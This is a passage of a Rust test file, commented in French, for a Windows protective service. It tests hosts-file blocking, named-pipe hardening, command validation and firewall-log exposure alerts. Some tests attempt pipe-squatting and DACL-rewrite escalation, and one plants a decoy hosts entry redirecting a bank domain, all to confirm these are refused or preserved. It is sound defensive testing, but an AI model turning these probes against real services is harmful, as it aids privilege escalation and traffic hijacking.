    let faux = [utilisateur, format!("{DEBUT_BLOC}\r\n10.6.6.6 banque.test\r\n").as_bytes()].concat();
    let n = nouveau_contenu(&faux, &d(&["c.test"])).unwrap();
    assert!(n.starts_with(&faux), "le faux début de bloc et la ligne suivante sont gardés");
    // Écritures successives (relecture de #54) : faux début AVANT le vrai bloc ; la seconde écriture ne doit rien
    // perdre de l'utilisateur, et une écriture répétée avec les mêmes domaines ne change rien (idempotence)
    let faux_avant = format!("# u\r\n{DEBUT_BLOC}\r\n10.0.0.9 nas.test\r\n# ligne de l'utilisateur\r\n").into_bytes();
    let un = nouveau_contenu(&faux_avant, &d(&["c.test"])).unwrap();
    assert!(un.starts_with(&faux_avant));
    let deux = nouveau_contenu(&un, &d(&["d.test"])).unwrap();
    let t = String::from_utf8(deux.clone()).unwrap();
    assert!(t.starts_with(std::str::from_utf8(&faux_avant).unwrap()), "seconde écriture : lignes de l'utilisateur perdues : {t:?}");
    assert!(t.contains("127.0.0.1\td.test") && !t.contains("c.test"), "{t:?}");
    assert_eq!(nouveau_contenu(&deux, &d(&["d.test"])).unwrap(), deux, "même domaines : contenu inchangé");
    assert_eq!(nouveau_contenu(&deux, &[]).unwrap(), faux_avant, "bloc retiré : exactement les lignes de l'utilisateur");
    // Deux blocs complets (fichier laissé ainsi par une version ancienne, ou édité à la main) : tous retirés, idempotent
    let deux = format!("# u\r\n{DEBUT_BLOC}\r\n127.0.0.1\ta.test\r\n{FIN_BLOC}\r\n# v\r\n{DEBUT_BLOC}\r\n127.0.0.1\tb.test\r\n{FIN_BLOC}\r\n# w\r\n").into_bytes();
    assert_eq!(nouveau_contenu(&deux, &[]).unwrap(), b"# u\r\n# v\r\n# w\r\n", "retrait complet : aucun bloc ne reste");
    let un = nouveau_contenu(&deux, &d(&["c.test"])).unwrap();
    let t = String::from_utf8(un.clone()).unwrap();
    assert_eq!(t.matches(DEBUT_BLOC).count(), 1, "{t:?}");
    assert!(!t.contains("a.test") && !t.contains("b.test") && t.contains("c.test"), "{t:?}");
    assert_eq!(nouveau_contenu(&un, &d(&["c.test"])).unwrap(), un, "idempotent après fusion des blocs");
    let (hors, bloc) = crate::blocage::decouper_hosts(&deux);
    assert_eq!(hors, ["# u", "# v", "# w"]);
    assert_eq!(bloc, ["a.test", "b.test"]);
    // Fin sans début avant le bloc : ligne de l'utilisateur, gardée
    let fin_seule = format!("{FIN_BLOC}\r\n# u\r\n").into_bytes();
    let n = nouveau_contenu(&fin_seule, &d(&["e.test"])).unwrap();
    assert!(n.starts_with(&fin_seule) && nouveau_contenu(&n, &[]).unwrap() == fin_seule);
    // Bloc en fin de fichier sans fin de ligne finale : jamais « \r\r\n », ni ligne laissée sans sa fin de ligne
    let sans_fin = format!("# u\r\n{DEBUT_BLOC}\r\n127.0.0.1\tf.test\r\n{FIN_BLOC}").into_bytes();
    let n = nouveau_contenu(&sans_fin, &d(&["g.test"])).unwrap();
    assert!(!n.windows(3).any(|w| w == b"\r\r\n") && n.starts_with(b"# u\r\n"), "{:?}", String::from_utf8_lossy(&n));
    assert_eq!(nouveau_contenu(&sans_fin, &[]).unwrap(), b"# u\r\n");
    // UTF-16 : refusé plutôt que cassé
    assert!(nouveau_contenu(&[0xFF, 0xFE, b'#', 0], &d(&["a.test"])).is_err());
}

#[test]
fn phase1_messages_malformes_tronques() {
    use crate::validation::Client;
    // Lecture : vide, BOM, seconde ligne ignorée, non UTF-8
    assert!(crate::validation::decoder_commande(b"").is_err());
    assert!(crate::validation::decoder_commande(b"   \r\n").is_err());
    assert_eq!(crate::validation::decoder_commande("\u{feff}{\"Action\":\"verification\"}\r\n{\"Action\":\"toutDebloquer\"}".as_bytes()).unwrap().action.as_deref(), Some("verification"));
    assert!(crate::validation::decoder_commande(&[0xff, 0xfe, 0x00, 0x7b]).is_err());
    // Toutes les troncatures et des milliers de variantes corrompues : jamais de panique ; une commande admise est
    // toujours une commande valide
    for valide in [
        br#"{"Action":"bloquer","Ip":"203.0.113.7","NomDns":"exemple.test","Raison":"flux de x"}"#.as_slice(),
        br#"{"Action":"quarantaine","Cible":"C:\\Users\\x\\a.exe","Raison":"r"}"#.as_slice(),
        br#"{"Action":"reglages","Valeur":"{\"Langue\":\"en\"}"}"#.as_slice(),
    ] {
        torturer(valide, &mut |o| {
            if let Ok(c) = crate::canal::admettre(o, Client::Administrateur, true) {
                assert_eq!(crate::validation::valider(&c), Ok(()));
            }
        });
    }
    // Débit dépassé : refus avant lecture, même pour une commande valide
    let r = crate::canal::admettre(br#"{"Action":"verification"}"#, Client::Administrateur, false).err().expect("refus");
    assert!(r.message.contains("Trop de commandes"), "{}", r.message);
}

#[test]
fn phase1_debit_du_canal() {
    use std::time::{Duration, Instant};
    let mut d = crate::validation::Debit::new(3, Duration::from_secs(10));
    let t = Instant::now();
    assert!(d.accepter(t) && d.accepter(t + Duration::from_secs(1)) && d.accepter(t + Duration::from_secs(2)));
    assert!(!d.accepter(t + Duration::from_secs(3)), "quatrième commande dans la fenêtre : refusée");
    assert!(!d.accepter(t + Duration::from_secs(9)), "un refus ne compte pas, mais la fenêtre est encore pleine");
    assert!(d.accepter(t + Duration::from_secs(10)), "la première est sortie de la fenêtre");
    assert!(!d.accepter(t + Duration::from_secs(10)));
}

/// Identité lue sur le jeton de la CONNEXION, après la lecture de la commande (durcissement du canal) : client au
/// niveau Identification (celui de l'interface et du script de mise à jour) identifié, même sans avoir rien écrit
/// (constaté : le jeton est celui de la connexion ; une commande vide est de toute façon refusée) ; client Anonymous :
/// « autre » (échec fermé)
#[test]
fn phase1_client_du_tube_identifie_sur_son_jeton() {
    use std::io::Write;
    use std::os::windows::fs::OpenOptionsExt;
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::Storage::FileSystem::{ReadFile, PIPE_ACCESS_DUPLEX, SECURITY_ANONYMOUS, SECURITY_IDENTIFICATION};
    use windows::Win32::System::Pipes::{ConnectNamedPipe, CreateNamedPipeW, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_WAIT};
    // Le client est ce processus de test : comparé à un calcul indépendant (IsUserAnAdmin : administrateur élevé).
    // Tests lancés élevés : le cas « administrateur » est exercé ; sinon « autre » (et le passage VM, en
    // administrateur, exerce le cas élevé avec le service réel)
    let attendu = if crate::natif::est_systeme() {
        crate::validation::Client::Systeme
    } else if unsafe { windows::Win32::UI::Shell::IsUserAnAdmin() }.as_bool() {
        crate::validation::Client::Administrateur
    } else {
        crate::validation::Client::Autre
    };
    for (essai, niveau, ecrit, voulu) in [
        ("identification", SECURITY_IDENTIFICATION.0, true, attendu),
        ("anonyme", SECURITY_ANONYMOUS.0, true, crate::validation::Client::Autre),
        ("rien écrit", SECURITY_IDENTIFICATION.0, false, attendu),
    ] {
        let nom = format!(r"\\.\pipe\d4t-essai-phase1-client-{}-{}", std::process::id(), essai.len());
        let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
        let tube = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 512, 512, 0, None) };
        assert!(!tube.is_invalid());
        let n = nom.clone();
        let client = std::thread::spawn(move || {
            let mut c = std::fs::OpenOptions::new().read(true).write(true).security_qos_flags(niveau).open(&n).unwrap();
            if ecrit {
                c.write_all(b"x").unwrap();
            }
            std::thread::sleep(std::time::Duration::from_millis(500));
        });
        let _ = unsafe { ConnectNamedPipe(tube, None) };
        if ecrit {
            let mut b = [0u8; 1];
            let mut lus = 0u32;
            assert!(unsafe { ReadFile(tube, Some(&mut b), Some(&mut lus), None) }.is_ok() && lus == 1, "{essai} : lecture");
        }
        let (vu, sid) = crate::natif::identite_client_tube(HANDLE(tube.0));
        assert_eq!(vu, voulu, "{essai} : client du tube mal identifié");
        assert_eq!(sid.is_empty(), essai == "anonyme", "{essai} : SID lu seulement sur un jeton");
        client.join().unwrap();
        unsafe { let _ = CloseHandle(tube); }
    }
    // Handle invalide : « autre » (échec fermé)
    assert_eq!(crate::natif::client_tube(windows::Win32::Foundation::INVALID_HANDLE_VALUE), crate::validation::Client::Autre);
}

/// Durcissement du canal, IPC-04 : la réponse est écrite en un délai borné ; un client qui ne la lit jamais (réponse
/// plus grande que le tampon du tube : l'écriture elle-même bloquerait) ne bloque pas le canal, un client qui la lit
/// la reçoit en entier
#[test]
fn canal_reponse_bornee_client_qui_ne_lit_pas() {
    use std::io::Read;
    use std::time::{Duration, Instant};
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::Storage::FileSystem::PIPE_ACCESS_DUPLEX;
    use windows::Win32::System::Pipes::{ConnectNamedPipe, CreateNamedPipeW, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_WAIT};
    for (essai, taille, lit) in [("muet, petite réponse", 100usize, false), ("muet, grande réponse", 4000, false), ("lecteur", 4000, true)] {
        let nom = format!(r"\\.\pipe\d4t-essai-ipc04-{}-{}-{}", std::process::id(), taille, lit);
        let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
        let tube = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 512, 512, 0, None) };
        assert!(!tube.is_invalid());
        let n = nom.clone();
        let client = std::thread::spawn(move || {
            let mut c = std::fs::OpenOptions::new().read(true).write(true).open(&n).unwrap();
            let mut recu = Vec::new();
            if lit {
                let mut b = [0u8; 1024];
                while !recu.ends_with(b"\n") {
                    let k = c.read(&mut b).unwrap();
                    assert!(k > 0);
                    recu.extend_from_slice(&b[..k]);
                }
            }
            // Le client garde la connexion ouverte, sans (plus) rien lire
            std::thread::sleep(Duration::from_secs(4));
            recu.len()
        });
        let _ = unsafe { ConnectNamedPipe(tube, None) };
        let mut sortie = vec![b'a'; taille - 2];
        sortie.extend_from_slice(b"\r\n");
        let debut = Instant::now();
        let ok = crate::canal::ecrire_reponse(HANDLE(tube.0), &sortie, Duration::from_millis(800));
        let duree = debut.elapsed();
        assert!(duree < Duration::from_secs(3), "{essai} : écriture non bornée ({duree:?})");
        assert_eq!(ok, lit, "{essai} : réponse lue ?");
        unsafe { let _ = CloseHandle(tube); }
        let recu = client.join().unwrap();
        assert_eq!(recu, if lit { taille } else { 0 }, "{essai} : réponse reçue en entier");
    }
}

/// Audit du 2026-11-23, A-1-4 : droits du tube lus par Windows sur le SDDL du service (et du mode console). Hors SYSTEM,
/// aucune entrée n'a FILE_CREATE_PIPE_INSTANCE (0x4, que donnait GENERIC_WRITE) ni droit générique : seulement
/// FILE_GENERIC_READ | FILE_WRITE_DATA (0x12008B)
#[test]
fn audit_a14_tube_sans_creation_d_instance_hors_systeme() {
    for console in [false, true] {
        let sddl = crate::canal::descripteur(console);
        let s = crate::natif::securite_de_sddl(&sddl).expect("SDDL du tube valide");
        assert!(!s.ace_inconnue && s.aces.iter().all(|a| a.autorise && !a.heritage_seul), "{sddl}");
        let sids: Vec<&str> = s.aces.iter().map(|a| a.sid.as_str()).collect();
        // S295-01 : entrée OWNER RIGHTS (S-1-3-4), qui remplace les droits implicites du propriétaire (WRITE_DAC)
        let attendus: &[&str] = if console { &["S-1-5-18", "S-1-5-32-544", "S-1-3-4", "S-1-5-11"] } else { &["S-1-5-18", "S-1-5-32-544", "S-1-3-4"] };
        assert_eq!(sids, attendus, "{sddl}");
        // Propriétaire SYSTEM en service ; en mode console, aucun (un compte non SYSTEM ne peut pas le donner à SYSTEM)
        assert_eq!(s.proprietaire, if console { "" } else { "S-1-5-18" }, "{sddl}");
        for a in &s.aces {
            if a.sid == "S-1-5-18" {
                assert_eq!(a.masque, 0x1000_0000, "SYSTEM : GENERIC_ALL (le service crée les instances)");
                continue;
            }
            assert_eq!(a.masque & 0x4, 0, "{} : FILE_CREATE_PIPE_INSTANCE ({sddl})", a.sid);
            assert_eq!(a.masque & 0xF000_0000, 0, "{} : droit générique ({sddl})", a.sid);
            assert_eq!(a.masque, 0x0012_008B, "{} : FILE_GENERIC_READ | FILE_WRITE_DATA ({sddl})", a.sid);
        }
    }
}

/// A-1-4 sur un vrai tube créé avec le SDDL du mode console (même entrée que les administrateurs, pour les utilisateurs
/// authentifiés : le test n'a pas besoin d'être élevé ; élevé, l'entrée des administrateurs s'applique aussi) : créer
/// une instance de plus est refusé ; un client qui demande GENERIC_WRITE aussi ; le client de l'interface et des scripts
/// (lecture, écriture des données) envoie sa commande, lit la réponse et lit le PID du serveur
#[test]
fn audit_a14_tube_reel_instance_refusee_client_minimal_servi() {
    use std::io::{Read, Write};
    use std::os::windows::fs::OpenOptionsExt;
    use std::os::windows::io::AsRawHandle;
    use std::time::Duration;
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::{CloseHandle, HANDLE, HLOCAL, LocalFree};
    use windows::Win32::Security::Authorization::{ConvertStringSecurityDescriptorToSecurityDescriptorW, SDDL_REVISION_1};
    use windows::Win32::Security::{PSECURITY_DESCRIPTOR, SECURITY_ATTRIBUTES};
    use windows::Win32::Storage::FileSystem::{FILE_GENERIC_READ, FILE_WRITE_DATA, PIPE_ACCESS_DUPLEX, PIPE_ACCESS_INBOUND, SECURITY_IDENTIFICATION};
    use windows::Win32::System::Pipes::{ConnectNamedPipe, CreateNamedPipeW, GetNamedPipeServerProcessId, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_UNLIMITED_INSTANCES, PIPE_WAIT};
    let nom = format!(r"\\.\pipe\d4t-essai-a14-{}", std::process::id());
    let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
    let sddl: Vec<u16> = crate::canal::descripteur(true).encode_utf16().chain(Some(0)).collect();
    // Instances illimitées : un refus ne peut venir que des droits, jamais du nombre d'instances
    let creer = |mode| unsafe {
        let mut sd = PSECURITY_DESCRIPTOR::default();
        ConvertStringSecurityDescriptorToSecurityDescriptorW(PCWSTR(sddl.as_ptr()), SDDL_REVISION_1, &mut sd, None).unwrap();
        let attributs = SECURITY_ATTRIBUTES { nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32, lpSecurityDescriptor: sd.0, bInheritHandle: false.into() };
        let t = CreateNamedPipeW(PCWSTR(large.as_ptr()), mode, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, PIPE_UNLIMITED_INSTANCES, 512, 512, 0, Some(&attributs));
        let code = windows::core::Error::from_win32().code().0 as u32 & 0xFFFF;
        let _ = LocalFree(HLOCAL(sd.0));
        (t, code)
    };
    let (tube, _) = creer(PIPE_ACCESS_DUPLEX);
    assert!(!tube.is_invalid(), "première instance");
    // Client qui demande GENERIC_WRITE (donc FILE_CREATE_PIPE_INSTANCE) : refusé
    let large_droits = std::fs::OpenOptions::new().read(true).write(true).security_qos_flags(SECURITY_IDENTIFICATION.0).open(&nom);
    assert_eq!(large_droits.err().and_then(|e| e.raw_os_error()), Some(5), "client GENERIC_READ | GENERIC_WRITE refusé");
    // S295-01 : ce processus est le PROPRIÉTAIRE du tube (il l'a créé) ; sans l'entrée OWNER RIGHTS, il ouvrait le tube
    // avec WRITE_DAC (droit implicite du propriétaire), réécrivait la DACL, puis créait une instance. Refusé (code 5)
    for (essai, droits) in [("WRITE_DAC", 0x0004_0000u32), ("WRITE_OWNER", 0x0008_0000)] {
        let r = std::fs::OpenOptions::new().access_mode(droits).security_qos_flags(SECURITY_IDENTIFICATION.0).open(&nom);
        assert_eq!(r.err().and_then(|e| e.raw_os_error()), Some(5), "{essai} accordé au propriétaire du tube");
    }
    // Client de l'interface et des scripts : lecture et écriture des données seulement
    let n = nom.clone();
    let client = std::thread::spawn(move || {
        let mut c = std::fs::OpenOptions::new().access_mode(FILE_GENERIC_READ.0 | FILE_WRITE_DATA.0).security_qos_flags(SECURITY_IDENTIFICATION.0).open(&n).unwrap();
        let mut pid = 0u32;
        let lu = unsafe { GetNamedPipeServerProcessId(HANDLE(c.as_raw_handle()), &mut pid) }.is_ok();
        c.write_all(b"{\"Action\":\"verification\"}\n").unwrap();
        let mut recu = Vec::new();
        let mut b = [0u8; 64];
        while !recu.ends_with(b"\n") {
            let k = c.read(&mut b).unwrap();
            assert!(k > 0);
            recu.extend_from_slice(&b[..k]);
        }
        (lu, pid, recu)
    });
    let _ = unsafe { ConnectNamedPipe(tube, None) };
    let demande = crate::canal::lire_commande(HANDLE(tube.0), Duration::from_secs(5));
    assert_eq!(demande, b"{\"Action\":\"verification\"}\n", "commande reçue");
    assert!(crate::canal::ecrire_reponse(HANDLE(tube.0), b"{\"Ok\":true}\r\n", Duration::from_secs(5)), "réponse lue par le client");
    let (lu, pid, recu) = client.join().unwrap();
    assert!(lu && pid == std::process::id(), "PID du serveur lisible par le client (vérification de l'interface)");
    assert_eq!(recu, b"{\"Ok\":true}\r\n");
    // Instance de plus, en duplex comme en entrée seule : refusée (avant : accordée par GENERIC_WRITE)
    for (essai, mode) in [("duplex", PIPE_ACCESS_DUPLEX), ("entrée seule", PIPE_ACCESS_INBOUND)] {
        let (autre, code) = creer(mode);
        if !autre.is_invalid() {
            unsafe { let _ = CloseHandle(autre); }
        }
        assert!(autre.is_invalid() && code == 5, "{essai} : instance de plus créée par un client (code {code})");
    }
    unsafe { let _ = CloseHandle(tube); }
}

/// Durcissement du canal (relecture indépendante, accord du mainteneur) : câblage. Clients distants refusés par le tube ;
/// identité lue sur le jeton de la connexion, après la lecture, jamais plus sur le PID ; réponse écrite en un délai
/// borné ; clients du service (interface, script de mise à jour) au niveau Identification, avec lecture bornée côté
/// interface
#[test]
fn canal_durcissement_cablage() {
    let canal = include_str!("canal.rs").replace("\r\n", "\n");
    assert!(canal.contains("PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS,"), "clients distants refusés");
    let t = &canal[canal.find("fn traiter(").unwrap()..];
    assert!(t.find("lire_commande(tube, DELAI_LECTURE)").unwrap() < t.find("identite_client_tube(tube)").unwrap(), "identité lue après la commande");
    assert!(t.contains("ecrire_reponse(tube, &sortie, DELAI_ECRITURE) && debut.elapsed() >= DELAI_ECRITURE") && !t.contains("FlushFileBuffers"), "réponse bornée, journal à l'échéance seulement (S168-01)");
    let g = &canal[canal.find("pub fn avec_echeance").unwrap()..canal.find("pub fn lire_commande").unwrap()];
    assert!(g.contains("std::thread::Builder::new()") && !g.contains("std::thread::spawn("), "fil de garde sans panique (R1)");
    let n = include_str!("natif.rs");
    let f = &n[n.find("pub fn identite_client_tube(").unwrap()..];
    let f = &f[..f.find("fn identite_jeton(").unwrap()];
    assert!(f.contains("ImpersonateNamedPipeClient(tube)") && f.contains("OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, true"), "jeton de la connexion");
    assert!(f.contains("retour_ou_arret(RevertToSelf()"), "retour à soi vérifié");
    assert!(!n.contains("GetNamedPipeClientProcessId"), "plus d'identification par le PID");
    // A-1-4 : clients en lecture et écriture des données seulement (GENERIC_WRITE, que demande PipeDirection.InOut, est
    // refusé par les droits du tube)
    let maj = include_str!("maj.rs");
    assert!(maj.contains("[IO.Pipes.PipeAccessRights]'ReadData, WriteData', [IO.Pipes.PipeOptions]::None, [Security.Principal.TokenImpersonationLevel]::Identification, [IO.HandleInheritability]::None)"), "script de mise à jour");
    assert!(!maj.contains("PipeDirection"), "script de mise à jour sans GENERIC_WRITE");
    let gui = include_str!("../../src/Gui.cs");
    assert!(gui.contains("PipeAccessRights.ReadData | PipeAccessRights.WriteData, PipeOptions.None, TokenImpersonationLevel.Identification, HandleInheritability.None)"), "interface au niveau Identification");
    assert!(!gui.contains("PipeDirection.InOut"), "interface sans GENERIC_WRITE");
    assert!(gui.contains("DELAI_REPONSE"), "lecture bornée côté interface");
}

/// Serveur de tube de test : accepte un client, lit une ligne, répond `reponse` ; renvoie la ligne reçue. Tube créé avec
/// les droits du service en mode console (A-1-4 : le client doit se contenter de lire et d'écrire les données)
fn serveur_tube(nom: &str, reponse: &'static str) -> std::thread::JoinHandle<String> {
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::{CloseHandle, HANDLE, HLOCAL, LocalFree};
    use windows::Win32::Security::Authorization::{ConvertStringSecurityDescriptorToSecurityDescriptorW, SDDL_REVISION_1};
    use windows::Win32::Security::{PSECURITY_DESCRIPTOR, SECURITY_ATTRIBUTES};
    use windows::Win32::Storage::FileSystem::{FlushFileBuffers, ReadFile, WriteFile, PIPE_ACCESS_DUPLEX};
    use windows::Win32::System::Pipes::{ConnectNamedPipe, CreateNamedPipeW, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_WAIT};
    let chemin: Vec<u16> = format!(r"\\.\pipe\{nom}").encode_utf16().chain(Some(0)).collect();
    let sddl: Vec<u16> = crate::canal::descripteur(true).encode_utf16().chain(Some(0)).collect();
    let tube = unsafe {
        let mut sd = PSECURITY_DESCRIPTOR::default();
        ConvertStringSecurityDescriptorToSecurityDescriptorW(PCWSTR(sddl.as_ptr()), SDDL_REVISION_1, &mut sd, None).unwrap();
        let attributs = SECURITY_ATTRIBUTES { nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32, lpSecurityDescriptor: sd.0, bInheritHandle: false.into() };
        let t = CreateNamedPipeW(PCWSTR(chemin.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 512, 512, 0, Some(&attributs));
        let _ = LocalFree(HLOCAL(sd.0));
        t
    };
    assert!(!tube.is_invalid());
    let brut = tube.0 as usize;
    std::thread::spawn(move || unsafe {
        let h = HANDLE(brut as _);
        let _ = ConnectNamedPipe(h, None);
        let mut recu = Vec::new();
        let mut octet = [0u8; 1];
        let mut n = 0u32;
        while ReadFile(h, Some(&mut octet), Some(&mut n), None).is_ok() && n == 1 {
            if octet[0] == b'\n' {
                break;
            }
            recu.push(octet[0]);
        }
        if !recu.is_empty() {
            let _ = WriteFile(h, Some(format!("{reponse}\r\n").as_bytes()), None, None);
            let _ = FlushFileBuffers(h);
        }
        let _ = CloseHandle(h);
        String::from_utf8_lossy(&recu).trim_end_matches('\r').to_string()
    })
}

fn powershell_sortie(script: &str) -> String {
    let s = std::process::Command::new("powershell.exe").args(["-NoProfile", "-NonInteractive", "-Command", script]).env_remove("PSModulePath").output().unwrap();
    assert!(s.status.success(), "{}", String::from_utf8_lossy(&s.stderr));
    String::from_utf8_lossy(&s.stdout).trim().to_string()
}

#[test]
fn lot2_canal_code_de_production_sur_un_vrai_tube() {
    // Le code PowerShell EXACT du script de production (ps_canal), passé comme lui en ligne de commande à
    // powershell.exe : requête reçue par le serveur, filtre CIM, PID du serveur du tube
    use crate::maj::{ps_canal, script_installation, ParametresScript};
    let pid = std::process::id();
    let nom = format!("der4tizer-test-{pid}");
    // Pid-Service tel quel, sur un service qui existe partout (WMI) : filtre CIM correctement échappé
    let p = powershell_sortie(&format!("{}; Write-Output (Pid-Service)", ps_canal(&nom, "Winmgmt")));
    assert!(p.parse::<u32>().is_ok_and(|v| v > 0), "PID de Winmgmt : {p:?}");
    // Tube tenu par le processus attendu (ici le test, à la place du service) : requête exacte et réponse
    let serveur = serveur_tube(&nom, r#"{"Ok":true,"Message":"deR4Tizer 4.4"}"#);
    let sortie = powershell_sortie(&format!("{}; function Pid-Service {{ [uint32]{pid} }}; Write-Output ('REPONSE=' + (Lire-Reponse))", ps_canal(&nom, "Winmgmt")));
    // Avant la jonction : un client refusé par les droits du tube (A-1-4) laisse le serveur sans client, le test échoue
    // ici au lieu d'attendre sans fin
    assert_eq!(sortie, r#"REPONSE={"Ok":true,"Message":"deR4Tizer 4.4"}"#);
    let recu = serveur.join().unwrap();
    assert_eq!(recu, r#"{"Action":"verification"}"#, "requête envoyée au service");
    let c: crate::commun::Commande = serde_json::from_str(&recu).expect("JSON valide pour le service");
    assert_eq!(c.action.as_deref(), Some("verification"));
    // Tube tenu par un autre processus que le service : aucune requête envoyée, réponse nulle
    let serveur = serveur_tube(&nom, r#"{"Ok":true,"Message":"deR4Tizer 4.4"}"#);
    let sortie = powershell_sortie(&format!("{}; function Pid-Service {{ [uint32]1 }}; Write-Output ('NUL=' + ($null -eq (Lire-Reponse)))", ps_canal(&nom, "Winmgmt")));
    assert_eq!(serveur.join().unwrap(), "", "rien n'est envoyé à un tube squatté");
    assert_eq!(sortie, "NUL=True");
    // Le script de production embarque ce code tel quel, et sa syntaxe est valide
    let d = dossier_test("script-production");
    let (paquet, retour) = (d.join("n.msi"), d.join("a.msi"));
    let s = script_installation(&ParametresScript { version: "4.4", paquet: &paquet, sha_paquet: &"ab".repeat(32), retour: &retour,
        sha_retour: &"cd".repeat(32), journaux: &d, simulation: None });
    assert!(s.contains(&ps_canal("deR4Tizer", "deR4Tizer")));
    let f = d.join("script.ps1");
    std::fs::write(&f, &s).unwrap();
    let erreurs = powershell_sortie(&format!("$e = $null; [void][Management.Automation.Language.Parser]::ParseFile('{}', [ref]$null, [ref]$e); $e.Count", f.display()));
    assert_eq!(erreurs, "0");
    let _ = std::fs::remove_dir_all(&d);
}

/// Faux positifs « PC EXPOSÉ À INTERNET » (constatés le 2026-10-24) : le journal du pare-feu attribue au service les
/// paquets que reçoit sa socket de capture, et note les réponses aux connexions sortantes vers des ports éphémères.
/// Exposition réelle seulement : TCP vers un port en écoute, UDP hors de la plage dynamique, demande d'écho ICMP ;
/// jamais une ligne du service lui-même
#[test]
fn exposition_reelle_sans_faux_positifs() {
    use crate::parefeu::{exposition_reelle, plage_dynamique, ContexteExposition, LecteurJournal};
    let ctx = ContexteExposition { ecoute_tcp: [40001u16, 40002].into_iter().collect(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: Default::default() };
    assert!(!exposition_reelle("TCP", 50001, 4000, "-", &ctx), "ligne de la socket de capture du service");
    assert!(!exposition_reelle("TCP", 1550, 9999, "-", &ctx), "réponse vers un port éphémère, rien n'y écoute");
    assert!(exposition_reelle("TCP", 40001, 9999, "-", &ctx), "connexion entrante vers un port en écoute");
    assert!(!exposition_reelle("UDP", 50003, 9999, "-", &ctx), "réponse UDP vers un port dynamique");
    assert!(exposition_reelle("UDP", 3000, 9999, "-", &ctx), "UDP vers un port fixe");
    assert!(!exposition_reelle("ICMP", 0, 9999, "0", &ctx), "réponse d'écho");
    assert!(exposition_reelle("ICMP", 0, 9999, "8", &ctx), "demande d'écho venue d'Internet");
    // Sortie de netsh, en anglais comme en français
    assert_eq!(plage_dynamique("Protocol udp Dynamic Port Range\n---\nStart Port      : 49152\nNumber of Ports : 16384\n"), Some((49152, 65535)));
    assert_eq!(plage_dynamique("Plage de ports dynamiques du protocole tcp\n---\nPort de démarrage : 1024\nNombre de ports   : 64511\n"), Some((1024, 65534)));
    assert_eq!(plage_dynamique("rien"), None);
    // Lignes synthétiques au format du journal (adresses de documentation, RFC 5737) : seule la connexion vers un
    // port en écoute donne une alerte
    let d = dossier_test("exposition");
    let f = d.join("pfirewall.log");
    std::fs::write(&f, "#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid\n").unwrap();
    let mut lecteur = LecteurJournal::sur_fichier(f.clone());
    use std::io::Write;
    let mut o = std::fs::OpenOptions::new().append(true).open(&f).unwrap();
    for l in [
        "2026-01-01 10:00:01 ALLOW TCP 198.51.100.7 192.168.0.10 443 50001 0 - 0 0 0 - - - RECEIVE 4000",
        "2026-01-01 10:00:02 ALLOW TCP 198.51.100.20 192.168.0.10 443 50002 0 - 0 0 0 - - - RECEIVE 5000",
        "2026-01-01 10:00:03 ALLOW ICMP 192.0.2.53 192.168.0.10 - - 0 - - - - 0 0 - RECEIVE 4",
        "2026-01-01 10:00:04 ALLOW TCP 203.0.113.9 192.168.0.10 51515 40001 0 - 0 0 0 - - - RECEIVE 6000",
    ] {
        writeln!(o, "{l}").unwrap();
    }
    drop(o);
    let alertes = lecteur.lire(&|_| String::new(), &ctx);
    assert_eq!(alertes.len(), 1, "{:?}", alertes.iter().map(|a| a.raisons.clone()).collect::<Vec<_>>());
    assert!(alertes[0].raisons.contains("203.0.113.9") && alertes[0].port == 40001);
    let _ = std::fs::remove_dir_all(&d);
}

/// Client NTP de Windows : envoi du port local 123 vers time.windows.com:123, réponse de 123 vers 123, hors de la
/// plage dynamique. Reconnue par l'état du flux (envoi récent en sens inverse), pas par une liste de ports : le même
/// port 123 joint par une autre source, ou par la même source depuis un autre port, reste une exposition
#[test]
fn exposition_udp_reponse_reconnue_par_le_flux() {
    use crate::parefeu::{reponse_udp, ContexteExposition, FluxUdp, LecteurJournal, DELAI_REPONSE_UDP};
    use std::time::{Duration, Instant};
    let serveur: std::net::IpAddr = "192.0.2.123".parse().unwrap();
    let mut flux = FluxUdp::new();
    let maintenant = Instant::now();
    flux.insert((123, serveur, 123), maintenant);
    assert!(reponse_udp(&flux, 123, serveur, 123, maintenant), "réponse du serveur NTP");
    assert!(!reponse_udp(&flux, 123, "203.0.113.9".parse().unwrap(), 123, maintenant), "autre source vers le port 123");
    assert!(!reponse_udp(&flux, 123, serveur, 40000, maintenant), "même source, autre port distant");
    assert!(!reponse_udp(&flux, 123, serveur, 123, maintenant + DELAI_REPONSE_UDP + Duration::from_secs(1)), "envoi trop ancien");
    // Lignes du journal : envoi puis réponse, sans alerte ; la même source sans envoi préalable, avec alerte
    let ctx = ContexteExposition { ecoute_tcp: Default::default(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: Default::default() };
    let d = dossier_test("exposition-ntp");
    let f = d.join("pfirewall.log");
